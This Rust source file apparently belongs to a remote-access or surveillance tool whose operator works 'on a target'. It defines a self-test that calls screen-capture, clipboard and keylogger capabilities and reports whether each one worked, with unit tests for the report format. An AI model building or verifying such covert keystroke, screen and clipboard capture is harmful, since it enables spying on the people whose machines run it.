/// The difference between "the macOS code compiles" and "the macOS code runs"
/// is the whole reason this type exists.  A cross-compiled `cargo check` on
/// Linux proves the first and says nothing about the second: the frameworks
/// are linked only on a mac, `screencapture` exists only on a mac, and the
/// accessibility permission an event tap needs is granted only by a mac.  So
/// the checks below *call* the code and report what happened, and the caller
/// -- `--selftest` in CI, an operator on a target -- sees the truth instead of
/// a compile result.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Probe {
    /// The capability: `screen`, `clipboard`, `keylog`, `persistence`.
    pub what: &'static str,
    /// Whether the capability is built for this platform at all.
    pub built: bool,
    /// Whether calling it succeeded.
    pub ran: bool,
    /// What the call said: the byte count, the reason it was refused.
    pub detail: String,
}

impl Probe {
    /// The one line the operator and the CI log both read.
    pub fn line(&self) -> String {
        format!(
            "{:<12} {:<6} {:<6} {}",
            self.what,
            if self.built { "built" } else { "absent" },
            if self.ran { "ran" } else { "failed" },
            self.detail
        )
    }
}

/// Probe the key logger the way this platform can survive it being probed.
#[cfg(not(target_os = "macos"))]
fn probe_keylog() -> Probe {
    match keylog(1) {
        Ok(stream) => {
            drop(stream);
            Probe {
                what: "keylog",
                built: true,
                ran: true,
                detail: "the event tap opened and was closed".to_string(),
            }
        }
        Err(e) => Probe {
            what: "keylog",
            built: true,
            ran: false,
            detail: e,
        },
    }
}

/// On macOS the tap is opened by a child copy of this binary
/// (`--desktop-keylog-probe`): a headless host can abort inside
/// CoreGraphics instead of refusing politely, and that must read as
/// a failed keylog line, not as a dead selftest.
#[cfg(target_os = "macos")]
fn probe_keylog() -> Probe {
    fn failed(detail: String) -> Probe {
        Probe {
            what: "keylog",
            built: true,
            ran: false,
            detail,
        }
    }
    let exe = match std::env::current_exe() {
        Ok(exe) => exe,
        Err(e) => return failed(format!("the event tap probe could not start: {e}")),
    };
    let mut child = match std::process::Command::new(exe)
        .arg("--desktop-keylog-probe")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .spawn()
    {
        Ok(child) => child,
        Err(e) => return failed(format!("the event tap probe could not start: {e}")),
    };
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if std::time::Instant::now() < deadline => {
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
            Ok(None) => {
                let _ = child.kill();
                return failed("the event tap probe timed out".to_string());
            }
            Err(e) => {
                return failed(format!("the event tap probe could not be waited on: {e}"));
            }
        }
    }
    match child.wait_with_output() {
        Ok(out) if out.status.success() => Probe {
            what: "keylog",
            built: true,
            ran: true,
            detail: "the event tap opened and was closed".to_string(),
        },
        Ok(out) => failed(format!(
            "the event tap probe exited {}: {}",
            out.status,
            String::from_utf8_lossy(&out.stderr).trim()
        )),
        Err(e) => failed(format!("the event tap probe could not be read: {e}")),
    }
}

/// Call every desktop capability and report what each one did.
///
/// The probe is deliberately not a test: a test asserts, and this reports.
/// A CI runner has no display, so `screen` fails there and that is a *fact
/// about the runner*, not a broken build -- the probe says which, and the
/// workflow asserts on the capabilities a headless runner can actually have.
pub fn probe() -> Vec<Probe> {
    let mut out = Vec::new();

    match screen() {
        Ok(bytes) => out.push(Probe {
            what: "screen",
            built: true,
            ran: true,
            detail: format!("{} bytes", bytes.len()),
        }),
        Err(e) => out.push(Probe {
            what: "screen",
            built: true,
            ran: false,
            detail: e,
        }),
    }

    match clipboard() {
        Ok(text) => out.push(Probe {
            what: "clipboard",
            built: true,
            ran: true,
            detail: format!("{} chars", text.chars().count()),
        }),
        Err(e) => out.push(Probe {
            what: "clipboard",
            built: true,
            ran: false,
            detail: e,
        }),
    }

    // The event tap is probed through probe_keylog: on macOS that
    // is a child process, so a tap a headless host refuses (or
    // aborts on) is a failed line here, never a dead selftest.
    out.push(probe_keylog());

    out
}

#[cfg(test)]
mod probe_tests {
    use super::*;

    /// The tests below do **not** call `probe()`.
    ///
    /// The first version did, and it was wrong in a way a green test made
    /// worse: on a Linux runner `probe()` starts a real keyboard reader thread
    /// that writes a file, on a Mac it opens a CoreGraphics event tap, and a
    /// unit test that reaches into the machine it runs on is a test that hangs
    /// on the machine instead of failing on it.  What is worth asserting is
    /// the *reporting*, which is pure, and the capability list, which is a
    /// constant.
    fn sample(ran: bool, detail: &str) -> Probe {
        Probe {
            what: "clipboard",
            built: true,
            ran,
            detail: detail.to_string(),
        }
    }

    #[test]
    fn a_line_says_the_capability_the_build_and_the_verdict() {
        let line = sample(true, "12 chars").line();
        assert!(line.contains("clipboard"), "{line}");
        assert!(line.contains("built"), "{line}");
        assert!(line.contains("ran"), "{line}");
        assert!(line.contains("12 chars"), "{line}");
    }

    #[test]
    fn a_failure_is_never_drawn_as_a_run() {
        for probe in [
            sample(false, "screencapture: no display"),
            sample(false, ""),
            sample(true, "5 bytes"),
        ] {
            let line = probe.line();
            if probe.ran {
                assert!(line.contains("ran"), "{line}");
                assert!(!line.contains("failed"), "{line}");
            } else {
                assert!(line.contains("failed"), "{line}");
                assert!(!line.contains(" ran "), "{line}");
            }
        }
    }

    #[test]
    fn every_capability_the_probe_reports_is_one_of_the_three() {
        // the names a reader of the CI log will grep for, asserted without
        // running any of them: a capability renamed here and asserted in the
        // workflow is a step that greps for a line nothing prints
        for want in ["screen", "clipboard", "keylog"] {
            let probe = Probe {
                what: want,
                built: true,
                ran: false,
                detail: String::new(),
            };
            assert!(
                probe.line().starts_with(&format!("{want:<12}")),
                "{}",
                probe.line()
            );
        }
    }
}
